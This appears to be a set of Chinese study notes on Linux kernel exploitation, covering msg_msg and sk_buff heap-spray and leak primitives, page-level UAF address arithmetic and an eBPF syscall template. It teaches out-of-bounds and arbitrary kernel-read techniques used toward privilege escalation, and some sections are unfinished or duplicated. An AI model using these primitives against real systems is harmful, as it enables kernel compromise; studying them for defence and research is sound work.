- msgget：创建一个消息队列
- msgsnd：向指定消息队列发送消息
- msgrcv：从指定消息队列接接收消息

当我们创建一个消息队列时，在内核空间中会创建一个 `msg_queue` 结构体，其表示一个消息队列：

```c
/* one msq_queue structure for each present queue on the system */
struct msg_queue {
	struct kern_ipc_perm q_perm;
	time64_t q_stime;		/* last msgsnd time */
	time64_t q_rtime;		/* last msgrcv time */
	time64_t q_ctime;		/* last change time */
	unsigned long q_cbytes;		/* current number of bytes on queue */
	unsigned long q_qnum;		/* number of messages in queue */
	unsigned long q_qbytes;		/* max number of bytes on queue */
	struct pid *q_lspid;		/* pid of last msgsnd */
	struct pid *q_lrpid;		/* last receive pid */

	struct list_head q_messages;
	struct list_head q_receivers;
	struct list_head q_senders;
} __randomize_layout;
```

##### msg_msg & msg_msgseg：近乎任意大小的对象分配

当我们调用 msgsnd 系统调用在指定消息队列上发送一条指定大小的 message 时，在内核空间中会创建这样一个结构体：

```c
/* one msg_msg structure for each message */
struct msg_msg {
	struct list_head m_list;
	long m_type;
	size_t m_ts;		/* message text size */
	struct msg_msgseg *next;
	void *security;
	/* the actual message follows immediately */
};
```

在内核当中这两个结构体形成一个如下结构的循环双向链表：

[![image.png](E:\PWN\pwn.assets\wjzFeZiDUpxXVKJ.png)](https://s2.loli.net/2022/02/24/wjzFeZiDUpxXVKJ.png)



若是消息队列中只有一个消息则是这样：

[![image.png](E:\PWN\pwn.assets\sD9xtpaHrQ2uneZ.png)](https://s2.loli.net/2022/02/24/sD9xtpaHrQ2uneZ.png)



虽然 `msg_queue` 的大小基本上是固定的，但是 `msg_msg` 作为承载消息的本体**其大小是可以随着消息大小的改变而进行变动的**，去除掉 msg_msg 结构体本身的 0x30 字节的部分（或许可以称之为 header）**剩余的部分都用来存放用户数据**，因此内核分配的 object 的大小是跟随着我们发送的 message 的大小进行变动的

而当我们单次发送**大于【一个页面大小 - header size】**大小的消息时，内核会额外补充添加 `msg_msgseg` 结构体，其与 `msg_msg` 之间形成如下单向链表结构：

[![image.png](E:\PWN\pwn.assets\5IcVxRaFQtg3HCW.png)](https://s2.loli.net/2022/02/24/5IcVxRaFQtg3HCW.png)



同样地，单个 `msg_msgseg` 的大小最大为一个页面大小，因此超出这个范围的消息内核会额外补充上更多的 `msg_msgseg` 结构体

###### ① 分配（GFP_KERNEL_ACCOUNT）：msgsnd 系统调用

接下来我们来深入 msg_msg 的内部结构，阅读 msgsnd 源码可知，当我们在消息队列上发送一个 message 时，其首先会调用 `load_msg` 将该 message 拷贝到内核中

```c
static long do_msgsnd(int msqid, long mtype, void __user *mtext,
		size_t msgsz, int msgflg)
{
	struct msg_queue *msq;
	struct msg_msg *msg;
	int err;
	struct ipc_namespace *ns;
	DEFINE_WAKE_Q(wake_q);

	ns = current->nsproxy->ipc_ns;

	if (msgsz > ns->msg_ctlmax || (long) msgsz < 0 || msqid < 0)
		return -EINVAL;
	if (mtype < 1)
		return -EINVAL;

	msg = load_msg(mtext, msgsz);
    
    //...
```

而 `load_msg()` 最终会调用到 `alloc_msg()` 分配所需的空间

```c
struct msg_msg *load_msg(const void __user *src, size_t len)
{
	struct msg_msg *msg;
	struct msg_msgseg *seg;
	int err = -EFAULT;
	size_t alen;

	msg = alloc_msg(len);
```

阅读 `alloc_msg()` 源码可以发现，其以 msg_msg 结构体为核心生成如下结构：

- 对于大小在【一个页面再减掉作为 header 的 msg_msg 的 size】范围内的数据而言，内核仅会分配一个 size + header size 大小的 object（通过 kmalloc），其前 0x30 大小的部分存放 msg_msg 这一 header，剩余部分用以存放用户数据
- 对于大小超出【一个页面再减掉作为 header 的 msg_msg 的 size】范围的数据而言，其会额外生成 `msg_msgseg` 结构体来存放用户数据，通过 kmalloc 分配，大小为剩余未拷贝的用户数据大小加上 next 指针；该结构体与 msg_msg 的 next 成员形成一个**单向链表**，其前 8 字节存放指向下一个 msg_msgseg 的指针，若无则为 NULL

```c
static struct msg_msg *alloc_msg(size_t len)
{
	struct msg_msg *msg;
	struct msg_msgseg **pseg;
	size_t alen;

	alen = min(len, DATALEN_MSG);
	msg = kmalloc(sizeof(*msg) + alen, GFP_KERNEL_ACCOUNT);
	if (msg == NULL)
		return NULL;

	msg->next = NULL;
	msg->security = NULL;

	len -= alen;
	pseg = &msg->next;
	while (len > 0) {
		struct msg_msgseg *seg;

		cond_resched();

		alen = min(len, DATALEN_SEG);
		seg = kmalloc(sizeof(*seg) + alen, GFP_KERNEL_ACCOUNT);
		if (seg == NULL)
			goto out_err;
		*pseg = seg;
		seg->next = NULL;
		pseg = &seg->next;
		len -= alen;
	}

	return msg;

out_err:
	free_msg(msg);
	return NULL;
}
```

###### ② ：msgrcv 系统调用

IPC，有“发”自然伴随着有“收”，我们发送消息时该结构体在内核中被创建，相应地在我们接收消息时该结构体将被从内核中释放，通过 msgrcv 系统调用我们可以从指定的消息队列中接收指定大小的消息，内核首先会调用 `list_del()` 将其从 `msg_queue` 的双向链表上 unlink，之后再调用 `free_msg()` 释放 `msg_msg` 单向链表上的所有消息

```c
static long do_msgrcv(int msqid, void __user *buf, size_t bufsz, long msgtyp, int msgflg,
	       long (*msg_handler)(void __user *, struct msg_msg *, size_t))
{
    //...
    		list_del(&msg->m_list);
    //...
    		goto out_unlock0;
	//...
out_unlock0:
	ipc_unlock_object(&msq->q_perm);
	wake_up_q(&wake_q);
out_unlock1:
	rcu_read_unlock();
	if (IS_ERR(msg)) {
		free_copy(copy);
		return PTR_ERR(msg);
	}

	bufsz = msg_handler(buf, msg, bufsz);
	free_msg(msg);

	return bufsz;
}
```



###### ③ 读取：msgrcv 系统调用

IPC，有“发”自然伴随着有“收”，我们发送消息时该结构体在内核中被创建，相应地，在我们接收消息时 msg_msg 链上的对象上的内容会被拷贝到用户空间，其通过调用 `msg_handler()` 函数指针完成拷贝，对于 msgrcv 系统调用而言，由如下调用链传入该指针：

```c
SYS_msgrcv()
	ksys_msgrcv()
		do_msgrcv()
```

最终调用的是 `do_msg_fill()`：

```c
static long do_msg_fill(void __user *dest, struct msg_msg *msg, size_t bufsz)
{
	struct msgbuf __user *msgp = dest;
	size_t msgsz;

	if (put_user(msg->m_type, &msgp->mtype))
		return -EFAULT;

	msgsz = (bufsz > msg->m_ts) ? msg->m_ts : bufsz;
	if (store_msg(msgp->mtext, msg, msgsz))
		return -EFAULT;
	return msgsz;
}
```

在该函数中最终调用 `store_msg()` 完成消息向用户空间的拷贝，**拷贝循环的终止条件是单向链表末尾的 NULL 指针**，拷贝数据的**长度**主要依赖的是 **msg_msg 的 m_ts 成员**

```c
int store_msg(void __user *dest, struct msg_msg *msg, size_t len)
{
	size_t alen;
	struct msg_msgseg *seg;

	alen = min(len, DATALEN_MSG);
	if (copy_to_user(dest, msg + 1, alen))
		return -1;

	for (seg = msg->next; seg != NULL; seg = seg->next) {
		len -= alen;
		dest = (char __user *)dest + alen;
		alen = min(len, DATALEN_SEG);
		if (copy_to_user(dest, seg + 1, alen))
			return -1;
	}
	return 0;
}
```



###### MSG_COPY：读取但不释放

当我们在调用 msgrcv 接收消息时，相应的 msg_msg 链表便会被释放，但阅读源码我们会发现，当我们在调用 msgrcv 时若设置了 `MSG_COPY` 标志位，则**内核会将 message 拷贝一份后再拷贝到用户空间，原双向链表中的 message 并不会被 unlink**，从而我们便可以**多次重复地读取同一个** `msg_msg` 链条中数据

```c
static long do_msgrcv(int msqid, void __user *buf, size_t bufsz, long msgtyp, int msgflg,
	       long (*msg_handler)(void __user *, struct msg_msg *, size_t))
{
	//...

	if (msgflg & MSG_COPY) {
		if ((msgflg & MSG_EXCEPT) || !(msgflg & IPC_NOWAIT))
			return -EINVAL;
		copy = prepare_copy(buf, min_t(size_t, bufsz, ns->msg_ctlmax));
		if (IS_ERR(copy))
			return PTR_ERR(copy);
	}
	//...

	for (;;) {
		//...
		msg = find_msg(msq, &msgtyp, mode);
		if (!IS_ERR(msg)) {
			/*
			 * Found a suitable message.
			 * Unlink it from the queue.
			 */
			if ((bufsz < msg->m_ts) && !(msgflg & MSG_NOERROR)) {
				msg = ERR_PTR(-E2BIG);
				goto out_unlock0;
			}
			/*
			 * If we are copying, then do not unlink message and do
			 * not update queue parameters.
			 */
			if (msgflg & MSG_COPY) {
				msg = copy_msg(msg, copy);
				goto out_unlock0;
			}
```

这里需要注意的是当我们使用 `MSG_COPY` 标志位进行数据泄露时，其寻找消息的逻辑**并非像普通读取消息那样比对 msgtyp， 而是以 msgtyp 作为读取的消息序号**（即 `msgtyp == 0` 表示读取第 0 条消息，以此类推）

```c
static struct msg_msg *find_msg(struct msg_queue *msq, long *msgtyp, int mode)
{
	struct msg_msg *msg, *found = NULL;
	long count = 0;

	list_for_each_entry(msg, &msq->q_messages, m_list) {
		if (testmsg(msg, *msgtyp, mode) &&
		    !security_msg_queue_msgrcv(&msq->q_perm, msg, current,
					       *msgtyp, mode)) {
			if (mode == SEARCH_LESSEQUAL && msg->m_type != 1) {
				*msgtyp = msg->m_type - 1;
				found = msg;
			} else if (mode == SEARCH_NUMBER) {//MSG_COPY 对应分支
				if (*msgtyp == count)
					return msg;
			} else
				return msg;
			count++;
		}
	}

	return found ?: ERR_PTR(-EAGAIN);
}
```

同样的，对于 `MSG_COPY` 而言，数据的拷贝使用的是 `copy_msg()` 函数，其会比对**源消息的 m_ts 是否大于存储拷贝的消息的 m_ts ，若大于则拷贝失败**，而后者则为我们传入 `msgrcv()` 的 `msgsz`，因此若我们仅读取单条消息则需要保证**两者相等**

```c
struct msg_msg *copy_msg(struct msg_msg *src, struct msg_msg *dst)
{
	struct msg_msgseg *dst_pseg, *src_pseg;
	size_t len = src->m_ts;
	size_t alen;

	if (src->m_ts > dst->m_ts)// 有个 size 检查
		return ERR_PTR(-EINVAL);

	alen = min(len, DATALEN_MSG);
	memcpy(dst + 1, src + 1, alen);

	for (dst_pseg = dst->next, src_pseg = src->next;
	     src_pseg != NULL;//以源 msg 链表尾为终止
	     dst_pseg = dst_pseg->next, src_pseg = src_pseg->next) {

		len -= alen;
		alen = min(len, DATALEN_SEG);
		memcpy(dst_pseg + 1, src_pseg + 1, alen);
	}

	dst->m_type = src->m_type;
	dst->m_ts = src->m_ts;

	return dst;
}
```

###### ④ 数据泄露

**越界数据读取**

在拷贝数据时对长度的判断主要依靠的是 `msg_msg->m_ts`，我们不难想到的是：若是我们能够控制一个 msg_msg 的 header，将其 m_sz 成员改为一个较大的数，我们就能够**越界读取出最多将近一张内存页大小的数据**

此外，若 `msg_msg` 上还挂着一些 `msg_msgseg`，则我们也可以通过将 `m_ts` 改大的方式越界读出 `msg_msgseg` 附近的数据

> 例如堆喷一些大小为 32 的 `msg_msgseg` 与 `seq_operations`，然后便能利用越界读读到 `seq_operations` 从而泄露内核代码段基地址

**任意地址读**

对于大于一张内存页的数据而言内核会在 msg_msg 的基础上再补充加上 msg_msgseg 结构体，形成一个单向链表，我们不难想到的是：若是我们能够同时劫持 `msg_msg->m_ts` 与 `msg_msg->next`，我们**便能够完成内核空间中的任意地址读**

但这个方法有一个缺陷，无论是 `MSG_COPY` 还是常规的接收消息，其拷贝消息的过程的判断主要依据还是单向链表的 next 指针，因此若我们需要完成对特定地址向后的一块区域的读取，**我们需要保证该地址上的数据为 NULL**

**内核线性映射区（ direct mapping area）**

虽然我们不能直接读取当前 msg_msg 的 header，但我们不难想到的是：我们可以通过喷射大量的 msg_msg，从而**利用越界读来读取其他 msg_msg 的 header**，通过其双向链表成员泄露出一个“堆”上地址

那么这个“堆”上地址指向哪呢？让我们将目光重新放回 `msg_queue` 与 `msg_msg` 结构体之间的关系，当一个消息上只有一个 message 时，我们不难看出 msg_msg 的 prev 与 next 指针都指向 msg_queue 的 `q_messages` 域，对应地， msg_queue->q_message 的 prev 与 next 也同样指向 msg_msg 的 `m_list` 域

[![image.png](E:\PWN\pwn.assets\sD9xtpaHrQ2uneZ.png)](https://s2.loli.net/2022/02/24/sD9xtpaHrQ2uneZ.png)



因此我们可以获得到对应的 `msg_queue` 的地址，相应地，**我们可以将 msg_msg 的 next 指针指回 msg_queue，从而读出上面的指向 msg_msg 的指针，将未知的地址变为已知的地址**

**基于堆地址泄露的堆上连续内存搜索**

在我们完成对“堆”上地址的泄露之后，我们可以在每一次读取时**挑选已知数据为 NULL 的区域作为 next->next 以避免 kernel panic**，以此获得**连续的搜索内存的能力**，不过这需要我们拥有足够次数的更改 msg_msg 的 header 的能力





#### sk_buff初识

 说到 Linux kernel 的网络协议栈，我们毫无疑问无法绕开 `sk_buff` 这一基础结构体，但相比于他的常规功能，我们更加关注其在漏洞利用中给我们带来的便利

##### sk_buff：size >= 512 的对象分配

`sk_buff` 是 Linux kernel 网络协议栈中一个**重要的基础结构体**，其用以表示在网络协议栈中传输的一个「包」，但其结构体本身不包含一个包的数据部分，而是包含该包的各种属性，**数据包的本体数据则使用一个单独的 object 储存**

这个结构体成员比较多，我们主要关注核心部分

```c
struct sk_buff {
	union {
		struct {
			/* These two members must be first. */
			struct sk_buff		*next;
			struct sk_buff		*prev;

			// ...
	};

	// ...

	/* These elements must be at the end, see alloc_skb() for details.  */
	sk_buff_data_t		tail;
	sk_buff_data_t		end;
	unsigned char		*head,
				*data;
	unsigned int		truesize;
	refcount_t		users;

#ifdef CONFIG_SKB_EXTENSIONS
	/* only useable after checking ->active_extensions != 0 */
	struct skb_ext		*extensions;
#endif
};
```

`sk_buff` 结构体与其所表示的数据包形成如下结构，其中：

- `head` ：一个数据包**实际的起始处**（也就是为该数据包分配的 object 的首地址）
- `end` ：一个数据包实际的末尾（为该数据包分配的 object 的末尾地址）
- `data` ：**当前所在 layer 的数据包对应的起始地址**
- `tail` ：**当前所在 layer 的数据包对应的末尾地址**

data 和 tail 可以这么理解：数据包每经过网络层次模型中的一层都会被添加/删除一个 header （有时还有一个 tail），data 与 tail 便是用以对此进行标识的

[![image.png](E:\PWN\pwn.assets\AV8HsnZj2bUCl4J.png)](https://s2.loli.net/2022/03/31/AV8HsnZj2bUCl4J.png)



多个 `sk_buff` 之间形成双向链表结构，类似于 `msg_queue`，这里同样有一个 `sk_buff_head` 结构作为哨兵节点

[![image.png](E:\PWN\pwn.assets\U8CjYMBOcZ74s3W.png)](https://s2.loli.net/2022/04/11/U8CjYMBOcZ74s3W.png)





###### ① 分配（数据包：__GFP_NOMEMALLOC | __GFP_NOWARN）

在内核网络协议栈中很多地方都会用到该结构体，例如读写 socket 一类的操作都会造成包的创建，其最终都会调用到 `alloc_skb()` 来分配该结构体，而这个函数又是 `__alloc_skb()` 的 wrapper，不过需要注意的是其会从**独立的** `skbuff_fclone_cache `/ `skbuff_head_cache` 取 object

```c
struct sk_buff *__alloc_skb(unsigned int size, gfp_t gfp_mask,
			    int flags, int node)
{
	struct kmem_cache *cache;
	struct sk_buff *skb;
	u8 *data;
	bool pfmemalloc;

	cache = (flags & SKB_ALLOC_FCLONE)
		? skbuff_fclone_cache : skbuff_head_cache;

	if (sk_memalloc_socks() && (flags & SKB_ALLOC_RX))
		gfp_mask |= __GFP_MEMALLOC;

	/* Get the HEAD */
	if ((flags & (SKB_ALLOC_FCLONE | SKB_ALLOC_NAPI)) == SKB_ALLOC_NAPI &&
	    likely(node == NUMA_NO_NODE || node == numa_mem_id()))
		skb = napi_skb_cache_get();
	else
		skb = kmem_cache_alloc_node(cache, gfp_mask & ~GFP_DMA, node);
	if (unlikely(!skb))
		return NULL;
	prefetchw(skb);

	/* We do our best to align skb_shared_info on a separate cache
	 * line. It usually works because kmalloc(X > SMP_CACHE_BYTES) gives
	 * aligned memory blocks, unless SLUB/SLAB debug is enabled.
	 * Both skb->head and skb_shared_info are cache line aligned.
	 */
	size = SKB_DATA_ALIGN(size);
	size += SKB_DATA_ALIGN(sizeof(struct skb_shared_info));
	data = kmalloc_reserve(size, gfp_mask, node, &pfmemalloc);
	//...
```

`sk_buff` 虽然是从独立的 kmem_cache 中分配的，**但其对应的数据包不是**，我们在这里注意到分配数据包时使用的是 `kmalloc_reserve()`，最终会调用到 `__kmalloc_node_track_caller()`，**走常规的 kmalloc 分配路径**，因此我们仍然可以实现近乎任意大小 object 的分配与释放

因此 `sk_buff` 与 `msg_msg` 一样常被用来完成堆喷的工作，不同的是 `msg_msg` 带了一个 header，而 `sk_buff` 的数据包则带一个 tail——`skb_shared_info` 结构体

[![image.png](E:\PWN\pwn.assets\YQJMeIwR8P9hC1t.png)](https://s2.loli.net/2022/04/11/YQJMeIwR8P9hC1t.png)



```c
struct skb_shared_info {
	__u8		flags;
	__u8		meta_len;
	__u8		nr_frags;
	__u8		tx_flags;
	unsigned short	gso_size;
	/* Warning: this field is not always filled in (UFO)! */
	unsigned short	gso_segs;
	struct sk_buff	*frag_list;
	struct skb_shared_hwtstamps hwtstamps;
	unsigned int	gso_type;
	u32		tskey;

	/*
	 * Warning : all fields before dataref are cleared in __alloc_skb()
	 */
	atomic_t	dataref;

	/* Intermediate layers must ensure that destructor_arg
	 * remains valid until skb destructor */
	void *		destructor_arg;

	/* must be last field, see pskb_expand_head() */
	skb_frag_t	frags[MAX_SKB_FRAGS];
};
```

`skb_shared_info` 结构体的**大小为 320 字节，这意味着我们能够利用分配的 object 最小的大小也得是 512 字节，这无疑为我们的利用增添了几分难度**，但不可否认的是 `sk_buff` 仍为我们提供了较大对象的任意分配写入与释放

###### ② 释放

正所谓有发必有收，我们只需要沿着发送的路径接收该包就能将其释放掉，例如若是我们通过向套接字中写入数据创建了一个包，则从套接字中读出该包便能将其释放

在内核中调用的是 `kfree_skb()` 函数进行释放，对于数据，其最终会调用到 `skb_release_data()` ，在这其中调用到 `skb_free_head()` 进行释放：

```c
static void skb_free_head(struct sk_buff *skb)
{
	unsigned char *head = skb->head;

	if (skb->head_frag) {
		if (skb_pp_recycle(skb, head))
			return;
		skb_free_frag(head);
	} else {
		kfree(head);
	}
}
```

而 `sk_buff` 本身则通过 `kfree_skbmem()` 进行释放，主要就是直接放入对应的 kmem_cache 中：

```c
/*
 *	Free an skbuff by memory without cleaning the state.
 */
static void kfree_skbmem(struct sk_buff *skb)
{
	struct sk_buff_fclones *fclones;

	switch (skb->fclone) {
	case SKB_FCLONE_UNAVAILABLE:
		kmem_cache_free(skbuff_head_cache, skb);
		return;

	case SKB_FCLONE_ORIG:
		fclones = container_of(skb, struct sk_buff_fclones, skb1);

		/* We usually free the clone (TX completion) before original skb
		 * This test would have no chance to be true for the clone,
		 * while here, branch prediction will be good.
		 */
		if (refcount_read(&fclones->fclone_ref) == 1)
			goto fastpath;
		break;

	default: /* SKB_FCLONE_CLONE */
		fclones = container_of(skb, struct sk_buff_fclones, skb2);
		break;
	}
	if (!refcount_dec_and_test(&fclones->fclone_ref))
		return;
fastpath:
	kmem_cache_free(skbuff_fclone_cache, fclones);
}
```

从这里我们也可以看出 `sk_buff` 结构体也为我们提供了一个简陋的“菜单堆”功能，比较朴素的利用方式就是利用 `socketpair` 系统调用创建一对套接字，往其中一端写入以完成发包，从另一端读出以完成收包



### Page-level UAF

关于pipe_buffer的page映射的缓冲区如何查找的方式：

```shell
#在不开 kaslr 的情况下，page结构体的地址基本是：
0xffffffea00000000 + offset*0x40

#先将page的末6位取出整除0x40获得offset
offset = 0x0dbf40//0x40
#找到内核态基地址奖赏offset*0x1000
映射地址 =0xffff888000000000 + offset*0x1000 #未加偏移
```







### Cross-cache-attack

```
```





### bpf 初探

引用：[零日计划 — CVE-2020-8835：通过不正确的 eBPF 程序验证提升 Linux 内核权限 --- Zero Day Initiative — CVE-2020-8835: Linux Kernel Privilege Escalation via Improper eBPF Program Verification](https://www.zerodayinitiative.com/blog/2020/4/8/cve-2020-8835-linux-kernel-privilege-escalation-via-improper-ebpf-program-verification)

[【EBPF.0x00】eBPF 入门指北（一）：简介 - arttnba3's blog](https://arttnba3.cn/2023/05/31/EBPF_0X00/#0x00-一切开始之前)

#### ebpf 

从 linux-3.15 版本开始，linux 内核支持称为 `extended Berkeley Packet Filters` 的通用跟踪功能，简称为 `eBPF` 。此功能允许用户直接在 kernel space 中运行以类似汇编的指令集编写的 eBPF 程序，可用于最终某些内核功能。此功能还可用于过滤网络数据包。





所有的 BPF 功能都可以通过 BPF syscall 访问，该系统调用支持各种命令。在 man 手册中指出：

- 在当前视线中，所有 `bpf()` 都要求调用者具有 CAP_SYS_ADMIN 能力

这是不正确的，从 linux-4.4 开始，任何用户都可以通过将 ebpf 程序连接到他们拥有的 `socket` 来加载 eBPF 程序来运行该程序



##### ebpf progarm

eBPF 使用的指令集与标准 x86 程序集的非常有限的子集非常相似。有十个寄存器（加上一个堆栈指针），可以对寄存器执行所有基本的复制和算术运算，包括按位运算和移位

例如:

```c
//将寄存器3 设置值为 1
BPF_MOV64_IMM(BPF_REG_3,1)

//将寄存器7 算术右移 寄存器5 位， _IMM 表示立即数作为第二个操作数， _REG 表示寄存器作为第二个操作数
BPF_ALU64_REG(BPF_ARSH, BPF_REG_7, BPF_REG_5)
    

//跳过接下来的三条指令，如果 寄存器3 不等于 0
BPF_JMP_IMM(BPF_JNE, BPF_REG_3, 0, 3)
```

对于每个 `mov`，`alu`，`jmp` 指令，还有一个相对应的 32 位版本，仅在寄存器的较低 32 位上运行



最后还有内存加载和存储：

```c
//将 [reg9 + 24] 中的 64 位值加载到 reg3 中
BPF_LDX_MEM(BPF_DW, BPF_REG_3, BPF_REG_9, 24)
    
//将 寄存器6 的内容存储在 [reg8+0] 中
BPF_STX_MEM(BPF_DW, BPF_REG_8, BPF_REG_6, 0)
    
```



要运行 eBPF 程序，首先必须通过 BPF_PROG_LOAD 命令加载它，这将返回与程序相对应的文件描述符。然后可以将此文件描述符附加到 `socket`。然后为通过该套接字的每个数据包执行程序



##### eBPF 的运行过程

Linux 下 eBPF 的整体架构如下图所示：

[![image.png](E:\PWN\assets\HfExF3JwKX9nOvi.png)](https://s2.loli.net/2022/03/20/HfExF3JwKX9nOvi.png)

- 用户进程首先在用户空间编写相应的 BPF 字节码程序，传入内核
- 内核通过 `verifier` 对字节码程序进行安全性检查，通过检查后便通过 JIT 编译运行， eBPF 程序主要分为如下类型：
  - `kprobes`：内核中的动态跟踪，可以跟踪至内核中的函数入口或返回点
  - `uprobes`：用户空间中的动态跟踪，与 kprobes 不同的是跟踪的函数位于用户程序中
  - `tracepoints`：内核中的静态跟踪
  - `perf_events`：定时采样与 PMC
- 映射（map）作为用以保存数据的通用结构，可以在不同的 eBPF 程序之间或是用户进程与内核间共享数据



一个 eBPF 程序可以被挂载到多个事件上，不同的 eBPF 程序之间可以共享同一个映射



```GHERKIN
tracing     tracing    tracing    packet      packet     packet
event A     event B    event C    on eth0     on eth1    on eth2
 |             |         |          |           |          ^
 |             |         |          |           v          |
 --> tracing <--     tracing      socket    tc ingress   tc egress
      prog_1          prog_2      prog_3    classifier    action
      |  |              |           |         prog_4      prog_5
   |---  -----|  |------|          map_3        |           |
 map_1       map_2                              --| map_4 |--
```





##### 寄存器的映射：

| eBPF寄存器 | 映射x86_64寄存器 | 用途           |
| ---------- | ---------------- | -------------- |
| R0         | rax              | 函数返回值     |
| R1         | rdi              | argv1          |
| R2         | rsi              | argv2          |
| R3         | rdx              | argv3          |
| R4         | rcx              | argv4          |
| R5         | r8               | argv5          |
| R6         | rbx              | callee 保存    |
| R7         | r13              | callee 保存    |
| R8         | r14              | callee 保存    |
| R9         | r15              | callee 保存    |
| R10        | rbp              | 堆栈指针寄存器 |



当使用 ebpf helper 也就是 ebpf 的函数时，verify 会认为 r0~r5 是不安全的，不能直接对其他寄存器赋值

##### 模板：

```c



static __always_inline int bpf(int cmd, union bpf_attr *attr)
{
    return syscall(__NR_bpf, cmd, attr, sizeof(*attr));
}

#define BPF_RAW_INSN(CODE, DST, SRC, OFF, IMM) \
	((struct bpf_insn){                        \
		.code = CODE,                          \
		.dst_reg = DST,                        \
		.src_reg = SRC,                        \
		.off = OFF,                            \
		.imm = IMM})

#define BPF_LD_IMM64_RAW(DST, SRC, IMM)    \
	((struct bpf_insn){                    \
		.code = BPF_LD | BPF_DW | BPF_IMM, \
		.dst_reg = DST,                    \
		.src_reg = SRC,                    \
		.off = 0,                          \
		.imm = (__u32)(IMM)}),             \
		((struct bpf_insn){                \
			.code = 0,                     \
			.dst_reg = 0,                  \
			.src_reg = 0,                  \
			.off = 0,                      \
			.imm = ((__u64)(IMM)) >> 32})

#define BPF_MOV64_IMM(DST, IMM) BPF_RAW_INSN(BPF_ALU64 | BPF_MOV | BPF_K, DST, 0, 0, IMM)

#define BPF_MOV_REG(DST, SRC) BPF_RAW_INSN(BPF_ALU | BPF_MOV | BPF_X, DST, SRC, 0, 0)

#define BPF_MOV64_REG(DST, SRC) BPF_RAW_INSN(BPF_ALU64 | BPF_MOV | BPF_X, DST, SRC, 0, 0)

#define BPF_MOV_IMM(DST, IMM) BPF_RAW_INSN(BPF_ALU | BPF_MOV | BPF_K, DST, 0, 0, IMM)

#define BPF_RSH_REG(DST, SRC) BPF_RAW_INSN(BPF_ALU64 | BPF_RSH | BPF_X, DST, SRC, 0, 0)

#define BPF_LSH_IMM(DST, IMM) BPF_RAW_INSN(BPF_ALU64 | BPF_LSH | BPF_K, DST, 0, 0, IMM)

#define BPF_ALU64_IMM(OP, DST, IMM) BPF_RAW_INSN(BPF_ALU64 | BPF_OP(OP) | BPF_K, DST, 0, 0, IMM)

#define BPF_ALU64_REG(OP, DST, SRC) BPF_RAW_INSN(BPF_ALU64 | BPF_OP(OP) | BPF_X, DST, SRC, 0, 0)

#define BPF_ALU_IMM(OP, DST, IMM) BPF_RAW_INSN(BPF_ALU | BPF_OP(OP) | BPF_K, DST, 0, 0, IMM)

#define BPF_JMP_IMM(OP, DST, IMM, OFF) BPF_RAW_INSN(BPF_JMP | BPF_OP(OP) | BPF_K, DST, 0, OFF, IMM)

#define BPF_JMP_REG(OP, DST, SRC, OFF) BPF_RAW_INSN(BPF_JMP | BPF_OP(OP) | BPF_X, DST, SRC, OFF, 0)

#define BPF_JMP32_REG(OP, DST, SRC, OFF) BPF_RAW_INSN(BPF_JMP32 | BPF_OP(OP) | BPF_X, DST, SRC, OFF, 0)

#define BPF_JMP32_IMM(OP, DST, IMM, OFF) BPF_RAW_INSN(BPF_JMP32 | BPF_OP(OP) | BPF_K, DST, 0, OFF, IMM)

#define BPF_EXIT_INSN() BPF_RAW_INSN(BPF_JMP | BPF_EXIT, 0, 0, 0, 0)

#define BPF_LD_MAP_FD(DST, MAP_FD) BPF_LD_IMM64_RAW(DST, BPF_PSEUDO_MAP_FD, MAP_FD)

#define BPF_LD_IMM64(DST, IMM) BPF_LD_IMM64_RAW(DST, 0, IMM)

#define BPF_ST_MEM(SIZE, DST, OFF, IMM) BPF_RAW_INSN(BPF_ST | BPF_SIZE(SIZE) | BPF_MEM, DST, 0, OFF, IMM)

#define BPF_LDX_MEM(SIZE, DST, SRC, OFF) BPF_RAW_INSN(BPF_LDX | BPF_SIZE(SIZE) | BPF_MEM, DST, SRC, OFF, 0)

#define BPF_STX_MEM(SIZE, DST, SRC, OFF) BPF_RAW_INSN(BPF_STX | BPF_SIZE(SIZE) | BPF_MEM, DST, SRC, OFF, 0)

#define LOG_BUF_SIZE 65536


#define BPF_MAP_GET_ADDR(idx, dst)                                   \
    BPF_MOV64_REG(BPF_REG_1, BPF_REG_9),                             \ 
    BPF_MOV64_REG(BPF_REG_2, BPF_REG_10),                            \
    BPF_ALU64_IMM(BPF_ADD, BPF_REG_2, -4),                           \
    BPF_ST_MEM(BPF_W, BPF_REG_10, -4, idx),                          \
    BPF_RAW_INSN(BPF_JMP | BPF_CALL, 0, 0, 0,                        \  
                 BPF_FUNC_map_lookup_elem),                           \
    BPF_JMP_IMM(BPF_JNE, BPF_REG_0, 0, 1), BPF_EXIT_INSN(),          \ 
    BPF_MOV64_REG((dst), BPF_REG_0), BPF_MOV64_IMM(BPF_REG_0, 0)      \ 


char bpf_log_buf[LOG_BUF_SIZE];

#define ptr_to_u64(ptr) ((__u64)(unsigned long)(ptr))

int bpf_prog_load(enum bpf_prog_type type,
				  const struct bpf_insn *insns, int insn_cnt,
				  const char *license)
{
	union bpf_attr attr = {
		.prog_type = type,
		.insns = ptr_to_u64(insns),
		.insn_cnt = insn_cnt,
		.license = ptr_to_u64(license),
		.log_buf = ptr_to_u64(bpf_log_buf),
		.log_size = LOG_BUF_SIZE,
		.log_level = 1,
	};

	return bpf(BPF_PROG_LOAD, &attr);
}

bpf_map_create(unsigned int map_type, unsigned int key_size, 
               unsigned int value_size, unsigned int max_entries, unsigned int map_flags)
{
    union bpf_attr attr = {
        .map_type = map_type,
        .key_size = key_size,
        .value_size = value_size,
        .max_entries = max_entries,
        .map_flags = map_flags
    };

    return bpf(BPF_MAP_CREATE, &attr);
}

bpf_map_freeze(unsigned int map_fd){
       union bpf_attr attr = {
        .map_fd = map_fd
    };
    return bpf(BPF_MAP_FREEZE, &attr);
}

bpf_map_lookup_elem(int map_fd, const void *key, void *value)
{
    union bpf_attr attr = {
        .map_fd = map_fd,
        .key = (uint64_t) key,
        .value = (uint64_t) value,
    };

    return bpf(BPF_MAP_LOOKUP_ELEM, &attr);
}

// dst = map_lookup_elem(r9,idx)
// BPF map address acquisition macro
#define BPF_MAP_GET_ADDR(idx, dst)                                   \
    BPF_MOV64_REG(BPF_REG_1, BPF_REG_9),                             \ 
    BPF_MOV64_REG(BPF_REG_2, BPF_REG_10),                            \
    BPF_ALU64_IMM(BPF_ADD, BPF_REG_2, -4),                           \
    BPF_ST_MEM(BPF_W, BPF_REG_10, -4, idx),                          \
    BPF_RAW_INSN(BPF_JMP | BPF_CALL, 0, 0, 0,                        \  
                 BPF_FUNC_map_lookup_elem),                           \
    BPF_JMP_IMM(BPF_JNE, BPF_REG_0, 0, 1), BPF_EXIT_INSN(),          \ 
